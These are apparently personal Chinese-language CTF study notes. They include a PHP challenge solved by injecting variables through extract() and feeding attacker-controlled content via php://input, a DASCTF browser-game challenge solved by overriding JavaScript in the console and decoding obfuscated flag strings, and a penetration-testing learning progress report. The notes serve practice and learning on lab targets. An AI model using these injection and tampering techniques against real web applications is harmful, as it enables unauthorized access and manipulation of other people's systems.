默认删这 6 种：空格、\t（制表）、\n（换行）、\r（回车）、\0（NUL）、\x0B（垂直制表）；
第二个参数可以自定义“要删哪些字符”，比如 trim($s, " ;") 只删空格和分号；
返回新字符串，原变量不变（除非 $s = trim($s)）。
```
==例子
输入	输出
"AAA"	"AAA"
"AAA\n"	"AAA"
" AAA "	"AAA"
"\tAAA\r\n"	"AAA"
"A A"	"A A" ← 中间空格保留
"A\nB"	"A\nB" ← 中间换行保留
"\0AAA\x0B"	"AAA" ← NUL/VT 也删
""	""==

作用
```
$xmm = trim(file_get_contents($zm));   // 读到的内容 → 削掉首尾空白
```
trim 只削“首尾”的空白字符，中间的永远不动；本题里它让 body 末尾的换行不影响比较结果。

### 2.综上其实题目就好解了，刚开始解不出来是因为不甚了解“trim和 extract函数”

### 3.步骤，简述：

我们需要让file_get_contents里的\$变量=AAA（随便一个的都行）
<font color="red">这时就可以用php://input,这样当
\$变量=php://input时就可以让它去找body里的东西这时我再在body里构建AAA ,那么\$zm=AAA；z这样就闭环了。至于本题的
```
==与===：
== 只管“值像不像”，会先转类型（数字字符串按数值比，int 对字符串更宽松）；=== 要求“类型和字节都一模一样”。本题第一关留了个 == 的口子，但第二关的 === 把类型套利全部封死，所以最终只能靠“让读到的内容由自己决定”来通关.
```
因为我构造的字符串是全等的，故而直接通过
```
body 是 AAA，读出来也是 AAA，我写的 wsf、xlq 也是 AAA，所以：

php
$xmm == $wsf     "AAA" == "AAA"
$xlq === $xw     "AAA" === "AAA"
```

</font>

用bp抓包，构造post请求，在url里面构造

```
POST /index.php?wsf=AAA&zm=php://input&xlq=AAA&fn=php://input HTTP/1.1
```
因为extract()所以wsf=》\$wsf=AAA,其余一样
这样在url里面构造了就能得出答案

![ctf+ 回显](image-112.png)



## 捕鱼达人 fishjoy（DASCTF）

### 1.题目与入口

![alt text](image-120.png)
![alt text](image-121.png)
纯静态 H5 捕鱼游戏，无登录、无接口、无后端交互。首页 1965 字节，全是 meta 和内联 CSS，逻辑都在 `<script src>` 引用的 JS 里：

```
js/quark.base-1.0.0.alpha.min.js    ← Quark 游戏引擎
fishjoy.game.js                      ← 主逻辑
src/views/Player.js                  ← 玩家对象（flag 就在这里）
src/views/Fish.js / Cannon.js / Bullet.js / Num.js
src/R.js / Utils.js / fishjoy.js / FishManager.js / FishGroup.js
```

flag 在前端，F12 控制台就能打。

### 2.源码里的两条 alert

`src/views/Player.js` 的 `updateCoin()`：

```js
Player.prototype.updateCoin = function(coin, increase) {
    if (this["coin"] == 200)                     // 条件1：恰好 200
        alert("You really got the golden shark!!!\nthis is your flag1:\nDASCTF{d91c2bd2d78dfc9");

    if (increase) this.coin += coin;
    else this.coin = coin;
    if (this.coin > 999999) this.coin = 999999;  // 上限卡在 999999

    if (this["coin"] > 1000000)                  // 条件2：> 1000000
        alert("You really became a millionaire!!!\n this is your flag2:\n28169f1f35c88c1a2}");

    this.coinNum.setValue(this.coin);
};
```

| 条件 | 要求 | 能否自然触发 |
| --- | --- | --- |
| `coin == 200` | 恰好 200 |  玩到 200 |
| `coin > 1000000` | 大于一百万 |  上一行压成 999999，永远不成立 |

所以 flag1 能玩出来，flag2 必须改前端。

### 3.flag1：金币恰为 200

`game` 不在 window 上（它在 IIFE 里），直接 `game.player...` 会报 `game is not defined`：

![DevTools 里贴代码](image-115.png)

![Console 报错](image-116.png)

正确姿势是走 Quark 命名空间（`Q` 和 `Quark` 是同一个全局对象）：

```js
const g = Q.use("fish").game;
g.player.coin = 200;
g.player.updateCoin(0, true);      // 命中 coin == 200，弹 alert
```

![线上实测 flag1](image-117.png)

```text
You really got the golden shark!!!
this is your flag1:
DASCTF{d91c2bd2d78dfc9
```

### 4.flag2：百万富翁（必须改上限）

```js
const p = Q.use("fish").game.player;

p.updateCoin = function (c, i) {
  if (i) this.coin += c; else this.coin = c;
  if (this.coin > 1000000)
    alert("You really became a millionaire!!!\n this is your flag2:\n28169f1f35c88c1a2}");
  this.coinNum.setValue(this.coin);
};

p.coin = 1000001;
p.updateCoin(0, true);
```

![线上实测 flag2](image-118.png)

### 5.两段拼起来

![Flag 拼接](image-119.png)

```text
flag1: DASCTF{d91c2bd2d78dfc9
flag2:          28169f1f35c88c1a2}
──────────────────────────────────
DASCTF{d91c2bd2d78dfc928169f1f35c88c1a2}
```

### 6.踩坑

1. **`game is not defined`**：`var game` 在 IIFE 里，只挂到 `Q.use("fish").game`，不在 window。
2. **flag2 被 999999 卡死**：先把上限压到 999999 再判断 `> 1000000`，条件永不成立，必须覆写 `updateCoin`。
3. **coin 要“恰好” 200**：`== 200` 不是 `>= 200`，设 201 是拿不到 flag1 的。


## 方法2
##### 我用kali复现了一遍


```py
┌──(kali㉿kali)-[~]
└─$ mkdir -p ~/ctf/dasctf && cd ~/ctf/dasctf
                                                                                                                                        
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ curl -s http://86ce3817253a3d169accaad2.http-ctf2.dasctf.com/ -o index.html \
> curl -s http://86ce3817253a3d169accaad2.http-ctf2.dasctf.com/src/views/Player.js -o Player.js

ls 
(function(){

var ns = Q.use("fish"), game = ns.game;

var Player = ns.Player = function(props)
{
        this.id = null;
        this.coin = 0;
        this.numCapturedFishes = 0;

        this.cannon = null;
        this.cannonMinus = null;
        this.cannonPlus = null;
        this.coinNum = null;

        props = props || {};
        Q.merge(this, props, true);

        this.init();
};

Player.prototype.init = function()
{
        var me = this, power = 1;

        this.cannon = new ns.Cannon(ns.R.cannonTypes[power]);
        this.cannon.id = "cannon";
        this.cannon.x = game.bottom.x + 425;
        this.cannon.y = game.bottom.y + 60;
        this.cannon.y = game.height - 10;

        this.cannonMinus = new Q.Button(ns.R.cannonMinus);
        this.cannonMinus.id = "cannonMinus";
        this.cannonMinus.x = game.bottom.x + 340;
        this.cannonMinus.y = game.bottom.y + 36;
        this.cannonMinus.onEvent = function(e)
        {
                if(e.type == game.events[1])
                {
                        me.cannon.setPower(-1, true);
                }
        };

        this.cannonPlus = new Q.Button(ns.R.cannonPlus);
        this.cannonPlus.id = "cannonPlus";
        this.cannonPlus.x = this.cannonMinus.x + 140;
        this.cannonPlus.y = this.cannonMinus.y;
        this.cannonPlus.onEvent = function(e)
        {
                if(e.type == game.events[1])
                {
                        me.cannon.setPower(1, true);
                }
        };

        this.coinNum = new ns.Num({id:"coinNum", src:ns.R.numBlack, max:6, gap:3, autoAddZero:true});
        this.coinNum.x = game.bottom.x + 20;
        this.coinNum.y = game.bottom.y + 44;
        this.updateCoin(this.coin);

        game.stage.addChild(this.cannon, this.cannonMinus, this.cannonPlus, this.coinNum);
};

Player.prototype.fire = function(targetPoint)
{
        var cannon = this.cannon, power = cannon.power, speed = 5;
        if(this.coin < power) return;

        //cannon fire
        var dir = ns.Utils.calcDirection(cannon, targetPoint), degree = dir.degree;
        if(degree == -90) degree = 0;
        else if(degree < 0 && degree > -90) degree = -degree;
        else if(degree >= 180 && degree <= 270) degree = 180 - degree;
        cannon.fire(degree);

        //fire a bullet
        var sin = Math.sin(degree*Q.DEG_TO_RAD), cos = Math.cos(degree*Q.DEG_TO_RAD);
        var bullet = new ns.Bullet(ns.R.bullets[power - 1]);
        bullet.x = cannon.x + (cannon.regY + 20) * sin;
        bullet.y = cannon.y - (cannon.regY + 20) * cos;
        bullet.rotation = degree;
        bullet.power = power;
        bullet.speedX = speed * sin;
        bullet.speedY = speed * cos;
        game.stage.addChild(bullet);

        //deduct coin
        this.updateCoin(-power, true);
}

Player.prototype.captureFish = function(fish)
{
        this.updateCoin(fish.coin, true);
        this.numCapturedFishes++;
};

Player.prototype.updateCoin = function(coin, increase)
{
        var _0x3f85=['MxXCgw4=','w53DhVRWw6XDjcOJCMOOw7TDq8OfwrbDlzh5TCXDpsOzw5o0wpzComjDv2zDucO/w4nDsMODwpLDk8Kpw60eK07ChgzDmGpTJcOPECZowp0Gwq0awrp9wodQw5RuwoEPw74FJ3nDg2x8IkvCuMO4w5PCjMKJZMKF'];var _0x57fd=function(_0x3f85fc,_0x57fdeb){_0x3f85fc=_0x3f85fc-0x0;var _0x7e7913=_0x3f85[_0x3f85fc];if(_0x57fd['QdNQTS']===undefined){(function(){var _0xcb0aba=function(){var _0x6cac5c;try{_0x6cac5c=Function('return\x20(function()\x20'+'{}.constructor(\x22return\x20this\x22)(\x20)'+');')();}catch(_0x479e00){_0x6cac5c=window;}return _0x6cac5c;};var _0x53018a=_0xcb0aba();var _0x4e2b50='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';_0x53018a['atob']||(_0x53018a['atob']=function(_0x4d8305){var _0x53e907=String(_0x4d8305)['replace'](/=+$/,'');var _0x5236d9='';for(var _0x57832f=0x0,_0x568582,_0x3f6acc,_0xc1be7c=0x0;_0x3f6acc=_0x53e907['charAt'](_0xc1be7c++);~_0x3f6acc&&(_0x568582=_0x57832f%0x4?_0x568582*0x40+_0x3f6acc:_0x3f6acc,_0x57832f++%0x4)?_0x5236d9+=String['fromCharCode'](0xff&_0x568582>>(-0x2*_0x57832f&0x6)):0x0){_0x3f6acc=_0x4e2b50['indexOf'](_0x3f6acc);}return _0x5236d9;});}());var _0x44b03c=function(_0x5781e3,_0x3dff02){var _0x44eeb9=[],_0x39711b=0x0,_0x436728,_0x102d1e='',_0x20a9f5='';_0x5781e3=atob(_0x5781e3);for(var _0x5331a7=0x0,_0x18527c=_0x5781e3['length'];_0x5331a7<_0x18527c;_0x5331a7++){_0x20a9f5+='%'+('00'+_0x5781e3['charCodeAt'](_0x5331a7)['toString'](0x10))['slice'](-0x2);}_0x5781e3=decodeURIComponent(_0x20a9f5);var _0xc31143;for(_0xc31143=0x0;_0xc31143<0x100;_0xc31143++){_0x44eeb9[_0xc31143]=_0xc31143;}for(_0xc31143=0x0;_0xc31143<0x100;_0xc31143++){_0x39711b=(_0x39711b+_0x44eeb9[_0xc31143]+_0x3dff02['charCodeAt'](_0xc31143%_0x3dff02['length']))%0x100;_0x436728=_0x44eeb9[_0xc31143];_0x44eeb9[_0xc31143]=_0x44eeb9[_0x39711b];_0x44eeb9[_0x39711b]=_0x436728;}_0xc31143=0x0;_0x39711b=0x0;for(var _0x5d1acf=0x0;_0x5d1acf<_0x5781e3['length'];_0x5d1acf++){_0xc31143=(_0xc31143+0x1)%0x100;_0x39711b=(_0x39711b+_0x44eeb9[_0xc31143])%0x100;_0x436728=_0x44eeb9[_0xc31143];_0x44eeb9[_0xc31143]=_0x44eeb9[_0x39711b];_0x44eeb9[_0x39711b]=_0x436728;_0x102d1e+=String['fromCharCode'](_0x5781e3['charCodeAt'](_0x5d1acf)^_0x44eeb9[(_0x44eeb9[_0xc31143]+_0x44eeb9[_0x39711b])%0x100]);}return _0x102d1e;};_0x57fd['VVIgVH']=_0x44b03c;_0x57fd['LFKibg']={};_0x57fd['QdNQTS']=!![];}var _0x1d3f70=_0x57fd['LFKibg'][_0x3f85fc];if(_0x1d3f70===undefined){if(_0x57fd['TnYzix']===undefined){_0x57fd['TnYzix']=!![];}_0x7e7913=_0x57fd['VVIgVH'](_0x7e7913,_0x57fdeb);_0x57fd['LFKibg'][_0x3f85fc]=_0x7e7913;}else{_0x7e7913=_0x1d3f70;}return _0x7e7913;};if(this[_0x57fd('0x0','HhP[')]==0xc8)alert(_0x57fd('0x1','dhCd'));
        if(increase) this.coin += coin;
        else this.coin = coin;
        if(this.coin > 999999)this.coin = 999999;
        var _0x3dd2=['ZUXDiiA=','e8KafsKXw4XCgw3CiG/CgcKCw74rwqIow6w/UE4JwoHDi8KNw7o6wovDscOAw7nCq2nCiMKcwpMWw50QwrNLwqrCk8KJbsKuwrIPwrADLcOWZ8OCw4QKwqhpw5MgwrjDqRJqOsO2wpnCslLCoWhPw5Jkf3s='];var _0x2c19=function(_0x3dd25c,_0x2c1976){_0x3dd25c=_0x3dd25c-0x0;var _0x530883=_0x3dd2[_0x3dd25c];if(_0x2c19['gHJVOL']===undefined){(function(){var _0x397f23;try{var _0xbea9b2=Function('return\x20(function()\x20'+'{}.constructor(\x22return\x20this\x22)(\x20)'+');');_0x397f23=_0xbea9b2();}catch(_0x3d2bc0){_0x397f23=window;}var _0x2a3592='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';_0x397f23['atob']||(_0x397f23['atob']=function(_0x40d7cd){var _0x57d20e=String(_0x40d7cd)['replace'](/=+$/,'');var _0x49fcd6='';for(var _0x458113=0x0,_0x4c744d,_0x29ee61,_0x22bd83=0x0;_0x29ee61=_0x57d20e['charAt'](_0x22bd83++);~_0x29ee61&&(_0x4c744d=_0x458113%0x4?_0x4c744d*0x40+_0x29ee61:_0x29ee61,_0x458113++%0x4)?_0x49fcd6+=String['fromCharCode'](0xff&_0x4c744d>>(-0x2*_0x458113&0x6)):0x0){_0x29ee61=_0x2a3592['indexOf'](_0x29ee61);}return _0x49fcd6;});}());var _0x4828cd=function(_0x539a42,_0x30c639){var _0x32633f=[],_0x210c88=0x0,_0x244308,_0x38611c='',_0x53be88='';_0x539a42=atob(_0x539a42);for(var _0x3da0cc=0x0,_0x58f40f=_0x539a42['length'];_0x3da0cc<_0x58f40f;_0x3da0cc++){_0x53be88+='%'+('00'+_0x539a42['charCodeAt'](_0x3da0cc)['toString'](0x10))['slice'](-0x2);}_0x539a42=decodeURIComponent(_0x53be88);var _0x5952b7;for(_0x5952b7=0x0;_0x5952b7<0x100;_0x5952b7++){_0x32633f[_0x5952b7]=_0x5952b7;}for(_0x5952b7=0x0;_0x5952b7<0x100;_0x5952b7++){_0x210c88=(_0x210c88+_0x32633f[_0x5952b7]+_0x30c639['charCodeAt'](_0x5952b7%_0x30c639['length']))%0x100;_0x244308=_0x32633f[_0x5952b7];_0x32633f[_0x5952b7]=_0x32633f[_0x210c88];_0x32633f[_0x210c88]=_0x244308;}_0x5952b7=0x0;_0x210c88=0x0;for(var _0x327232=0x0;_0x327232<_0x539a42['length'];_0x327232++){_0x5952b7=(_0x5952b7+0x1)%0x100;_0x210c88=(_0x210c88+_0x32633f[_0x5952b7])%0x100;_0x244308=_0x32633f[_0x5952b7];_0x32633f[_0x5952b7]=_0x32633f[_0x210c88];_0x32633f[_0x210c88]=_0x244308;_0x38611c+=String['fromCharCode'](_0x539a42['charCodeAt'](_0x327232)^_0x32633f[(_0x32633f[_0x5952b7]+_0x32633f[_0x210c88])%0x100]);}return _0x38611c;};_0x2c19['PwsTAB']=_0x4828cd;_0x2c19['btETWH']={};_0x2c19['gHJVOL']=!![];}var _0x148a47=_0x2c19['btETWH'][_0x3dd25c];if(_0x148a47===undefined){if(_0x2c19['WBTYKG']===undefined){_0x2c19['WBTYKG']=!![];}_0x530883=_0x2c19['PwsTAB'](_0x530883,_0x2c1976);_0x2c19['btETWH'][_0x3dd25c]=_0x530883;}else{_0x530883=_0x148a47;}return _0x530883;};if(this[_0x2c19('0x0','fhy)')]>0xf4240)alert(_0x2c19('0x1','GK)i'));
        this.coinNum.setValue(this.coin);
};

})();                                                                                                                                        
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ 
                                                                                                                                        
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ ls -l                                    
总计 32
-rw-rw-r-- 1 kali kali 1328 12月 6日 04:30 decode.py
-rw-rw-r-- 1 kali kali 1965 12月 7日 05:51 index.html
-rw-rw-r-- 1 kali kali  934 12月 7日 05:41 kali_guide.sh
-rw-rw-r-- 1 kali kali 7855 12月 6日 04:45 Player.js
-rw-rw-r-- 1 kali kali 6554 12月 6日 04:30 repro.log
-rwxrwxr-x 1 kali kali 1858 12月 6日 04:30 repro.sh
                                                                                                                                        
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ grep -c atob Player.js            
2
                                                                                                                                        
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ grep -n "atob" Player.js | cut -cl-110
cut: 无效的字节或字符位置 ‘l-110’
请尝试执行 "cut --help" 来获取更多信息。
                                                                                                                                         
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ grep -n "atob" Player.js | cut -c1-110
100:    var _0x3f85=['MxXCgw4=','w53DhVRWw6XDjcOJCMOOw7TDq8OfwrbDlzh5TCXDpsOzw5o0wpzComjDv2zDucO/w4nDsMODwpLDk8Kp
104:    var _0x3dd2=['ZUXDiiA=','e8KafsKXw4XCgw3CiG/CgcKCw74rwqIow6w/UE4JwoHDi8KNw7o6wovDscOAw7nCq2nCiMKcwpMWw50Q
                                                                                                                                         
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ ^[[200~grep -oE "_0x[0-9a-f]+\('0x[0-9a-f]+','[^']*'\)" Player.js | sort -u~
zsh: bad pattern: ^[[200~grep
sort: 无效的选项 -- ~
请尝试执行 "sort --help" 来获取更多信息。
                                                                                                                                         
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ ^[[200~grep -oE "_0x[0-9a-f]+\('0x[0-9a-f]+','[^']*'\)" Player.js | sort -u 
zsh: bad pattern: ^[[200~grep
                                                                                                                                         
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ grep -oE "_0x[0-9a-f]+\('0x[0-9a-f]+','[^']*'\)" Player.js | sort -u  
_0x2c19('0x0','fhy)')
_0x2c19('0x1','GK)i')
_0x57fd('0x0','HhP[')
_0x57fd('0x1','dhCd')
                                                                                                                                         
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ grep -oE "if\(this\[_0x[0-9a-f]+\('0x0','[^']*'\)\][^;]{0,40}" Player.js
if(this[_0x57fd('0x0','HhP[')]==0xc8)alert(_0x57fd('0x1','dhCd'))
if(this[_0x2c19('0x0','fhy)')]>0xf4240)alert(_0x2c19('0x1','GK)i'))
                                                                                                                                                 
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ 
                                                                                                                                                 
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ python                                                       
Python 3.14.10 (main, Oct 26 2026, 15:12:11) [GCC 16.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> mkdir decode.py
  File "<python-input-0>", line 1
    mkdir decode.py
          ^^^^^^
SyntaxError: invalid syntax
>>> touchimport base64
... from urllib.parse import unquote_to_bytes
... 
... def rc4_codes(data, key):
...     S = list(range(256)); j = 0
...     for i in range(256):
...         j = (j + S[i] + key[i % len(key)]) % 256
...         S[i], S[j] = S[j], S[i]
...     i = j = 0; out = []
...     for c in data:
...         i = (i + 1) % 256
...         j = (j + S[i]) % 256
...         S[i], S[j] = S[j], S[i]
...         out.append(c ^ S[(S[i] + S[j]) % 256])
...     return out
... 
... def decode(b64, key):
...     raw = base64.b64decode(b64)                 # 等价 atob
...     pct = "".join("%%%02x" % b for b in raw)    # 每字节 → %XX
...     s = unquote_to_bytes(pct).decode("utf-8")   # 等价 decodeURIComponent
...     # 注意：RC4 作用在 charCode 上，不是 UTF-8 字节
...     return "".join(chr(x) for x in rc4_codes([ord(c) for c in s], [ord(c) for c in key])) >> decode.py
...     
  File "<python-input-1>", line 1
    touchimport base64
    ^^^^^^^^^^^
SyntaxError: invalid syntax. Did you mean 'import'?
>>> 
>>> exit()
                                                                                                                                                 
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ cd ~/ctf/dasctf                                                              
                                                                                                                                                 
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ nano decode.py                                                        
                                                                                                                                                 
┌──(kali㉿kali)-[~/ctf/dasctf]
└─$ cd ~           
                                                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ mkdir -p ~/practice && cd ~/practice \  
cmdand> nano hello.py 
cd: too many arguments
                                                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ mkdir -p ~/practice && cd ~/practice \
nano hello.py
cd: too many arguments
                                                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd ~/practice  
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ pwd   
/home/kali/practice
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ ls   
a  access.log  args.py  bad.py  genlog.sh  hello.py
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ nano hello.py 
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat hello.py 
print("hello, kali")
print("Anna")

                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat > hello2.py << 'PY'
heredoc> “你好”
heredoc> PY
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat > hello2.py << 'PY'
“你好”
PY
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat < ./a/file2.txt    
zsh: 没有那个文件或目录: ./a/file2.txt
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat < file2.txt 
zsh: 没有那个文件或目录: file2.txt
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat < /a/file2.txt
zsh: 没有那个文件或目录: /a/file2.txt
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat <~ /a/file2.txt
cat: /a/file2.txt: 没有那个文件或目录
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat < ~/practice/a/file2.txt
zsh: 没有那个文件或目录: /home/kali/practice/a/file2.txt
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ mkdir -p ~/practice && cd ~/practice  
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ nano footdben.py
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 footben.py "MxXCgw4=" "HhP["
python3 footben.py "<第二段长串>" "dhCd"
python3 footben.py "<第四段长串>" "GK)i"
python3: can't open file '/home/kali/practice/footben.py': [Errno 2] No such file or directory
python3: can't open file '/home/kali/practice/footben.py': [Errno 2] No such file or directory
python3: can't open file '/home/kali/practice/footben.py': [Errno 2] No such file or directory
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 footdben.py "MxXCgw4=" "HhP["
python3 footdben.py "<第二段长串>" "dhCd"
python3 footdben.py "<第四段长串>" "GK)i"
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 footdben.py "MxXCgw4=" "HhP["
python3 footdben.py "<第二段长串>" "dhCd"
python3 footdben.py "<第四段长串>" "GK)i"
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cat >> footdben.py << 'PY'  
heredoc> import sys                          
heredoc> if __name__=="__main__":            
heredoc> if len(sys.argv) != 3:               
heredoc> print("用法: python3 footdben.py <base64> <key>")
heredoc> sys.exit(1) 
heredoc> print(decode(sys.argv[1], sys.arvg[2]))
heredoc> PY
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ tail -n 10 footdben.py
    pct = "".join("%%%02x" % b for b in raw)    # 每字节 → %XX
    s = unquote_to_bytes(pct).decode("utf-8")   # 等价 decodeURIComponent
    # 注意：RC4 作用在 charCode 上，不是 UTF-8 字节
    return "".join(chr(x) for x in rc4_codes([ord(c) for c in s], [ord(c) for c in key]))
import sys
if __name__=="__main__":
if len(sys.argv) != 3:
print("用法: python3 footdben.py <base64> <key>")
sys.exit(1)
print(decode(sys.argv[1], sys.arvg[2]))
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 footdben.py "MxXCgw4=" "HhP["
  File "/home/kali/practice/footdben.py", line 25
    if len(sys.argv) != 3:
    ^^
IndentationError: expected an indented block after 'if' statement on line 24
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ nano footdben.py
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ nano footdben.py
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 decode.py "MxXCgw4=" "HhP["
python3 decode.py "<第二段长串>" "dhCd"
python3 decode.py "<第四段长串>" "GK)i"
python3: can't open file '/home/kali/practice/decode.py': [Errno 2] No such file or directory
python3: can't open file '/home/kali/practice/decode.py': [Errno 2] No such file or directory
python3: can't open file '/home/kali/practice/decode.py': [Errno 2] No such file or directory
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ python3 footdben.py "MxXCgw4=" "HhP["
python3 footdben.py "<第二段长串>" "dhCd"
python3 footdben.py "<第四段长串>" "GK)i"
coin
Traceback (most recent call last):
  File "/usr/lib/python3.14/base64.py", line 34, in _bytes_from_decode_data
    return s.encode('ascii')
           ~~~~~~~~^^^^^^^^^
UnicodeEncodeError: 'ascii' codec can't encode characters in position 1-5: ordinal not in range(128)

During handling of the above exception, another exception occurred:

Traceback (most recent call last):
  File "/home/kali/practice/footdben.py", line 29, in <module>
    print(decode(sys.argv[1], sys.argv[2]))
          ~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/home/kali/practice/footdben.py", line 18, in decode
    raw = base64.b64decode(b64)                 # 等价 atob
  File "/usr/lib/python3.14/base64.py", line 80, in b64decode
    s = _bytes_from_decode_data(s)
  File "/usr/lib/python3.14/base64.py", line 36, in _bytes_from_decode_data
    raise ValueError('string argument should contain only ASCII characters')
ValueError: string argument should contain only ASCII characters
Traceback (most recent call last):
  File "/usr/lib/python3.14/base64.py", line 34, in _bytes_from_decode_data
    return s.encode('ascii')
           ~~~~~~~~^^^^^^^^^
UnicodeEncodeError: 'ascii' codec can't encode characters in position 1-5: ordinal not in range(128)

During handling of the above exception, another exception occurred:

Traceback (most recent call last):
  File "/home/kali/practice/footdben.py", line 29, in <module>
    print(decode(sys.argv[1], sys.argv[2]))
          ~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/home/kali/practice/footdben.py", line 18, in decode
    raw = base64.b64decode(b64)                 # 等价 atob
  File "/usr/lib/python3.14/base64.py", line 80, in b64decode
    s = _bytes_from_decode_data(s)
  File "/usr/lib/python3.14/base64.py", line 36, in _bytes_from_decode_data
    raise ValueError('string argument should contain only ASCII characters')
ValueError: string argument should contain only ASCII characters
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ flag1: DASCTF{d91c2bd2d78dfc9
flag2:          28169f1f35c88c1a2}
──────────────────────────────────
DASCTF{d91c2bd2d78dfc928169\              
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ cd ~/practice
ls -l decode_all.py
python3 decode_all.py
-rw-rw-r-- 1 kali kali 1160 12月 7日 06:39 decode_all.py
coin
You really got the golden shark!!!
this is your flag1:
DASCTF{d91c2bd2d78dfc9
coin
You really became a millionaire!!!
 this is your flag2:
28169f1f35c88c1a2}
                                                                                                                                                 
┌──(kali㉿kali)-[~/practice]
└─$ sSsS
```



<a id="kali-study"></a>

## week 8
##### kali基础与渗透小测试

 学习进程报告

**学习者**：本地实验室（Kali + Windows 10 靶机）
**时间跨度**：2026-12-04 ～ 2026-12-13（10 天）
**当前阶段**：阶段 1 已完成；Web 入门进行中（sqli-labs Less-1~4 手工 UNION 注入）
**报告生成**：2026-12-11，2026-12-13 更新

---

## 一、总进度

```
阶段 0  Linux 命令行地基      ██████████ 90%   （主线已学完，练习未做全）
阶段 1  信息收集              █████████░ 90%   （端口/服务/枚举/凭据全走通）
阶段 2  Web 分析              ██░░░░░░░░ 15%   （sqli-labs Less-1~4 手工 UNION 注入）
阶段 3  漏洞利用              ███░░░░░░░ 30%   （会用现成工具，不会挖洞）
阶段 4  密码攻击              █████░░░░░ 50%   （喷洒/破解会，字典策略弱）
阶段 5  嗅探与中间人          █░░░░░░░░░ 10%   （TCP 三次握手 / -sS vs -sT 抓包）
阶段 6  逆向与取证            ░░░░░░░░░░  0%
阶段 7  权限维持与内网        ██░░░░░░░░ 20%   （计划任务/PsExec 会用）
阶段 8  报告输出              ████████░░ 80%   （已完成一份完整报告）
```

---

## 二、已完成内容

### 2.1 Linux 命令行基础（阶段 0）

**文档**：`linux-cli-training.md`（77.7 KB / 25 章 / 250+ 代码块）

| 模块 | 状态 |
|---|---|
| 第 0 课：命令命名规律（ls/grep/awk 来历） | ✅ 已学 |
| 第 0.5 课：命令结构（选项/参数/顺序） | ✅ 已学 |
| 核心符号速览（`\|` `>` `>>` `$()` `${}` `&&` `\|\|`） | ✅ 已学 |
| 任务 1：定位与导航 | ✅ 已练 |
| 任务 2：查看文件（cat/head/tail/less） | ✅ 已练 |
| 任务 3：查找文件（find） | ✅ 已练 |
| 任务 4：搜索内容（grep） | ✅ 已练 |
| 任务 5：管道与重定向 | ✅ 已练 |
| 任务 6：文本处理（awk/sort/uniq/cut） | ✅ 已练 |
| 任务 6.5：awk 入门 | ✅ 已学 |
| 任务 7：权限（chmod） | ⚠️ 未实操 |
| 任务 8-12 | ⚠️ 未系统学 |

**已能独立完成的命令**：

```
ls cd pwd cat head tail less find grep awk sed sort uniq cut wc
echo printf tee chmod chown ps ss ip ping curl wget
| > >> 2> 2>&1 && || $() ${} $(( )) {} * ? ~ . ..
for/while/if 循环与条件
heredoc（<< EOF）
```

**踩过并理解的坑**：

| 坑 | 教训 |
|---|---|
| `-l` 打成 `-1` | 字体里 1/l 混淆，报"无效的选项" |
| `/tmp` 重启被清空 | 练习数据放 `~/practice/` |
| `mkdir` 建了文件名 | 文件用 `>>`/`touch`，目录用 `mkdir` |
| `for ... do` 缺分号 | 单行需 `;`，多行不需要 |
| `touch` 不写内容 | 写内容用 `echo >` |
| `~` 不是 `/` | `~/tmp` = `/home/kali/tmp` ≠ `/tmp` |
| 赋值不输出 | 用 `echo $VAR` 看结果 |
| `$()` 不是 `${}` | 一个跑命令，一个取变量 |

### 2.2 环境配置（自己动手完成）

| 项目 | 结果 |
|---|---|
| fcuitx5 中文输入法 | ✅ 装好（含 Qt5/Qt6 前端，解决 qterminal 打不出中文） |
| 中文字体 | ✅ 1 个 → 31 个（Noto CJK） |
| Kali 资源 | ✅ 8 vCPU / 12 GB 内存 / 4 GB swap |
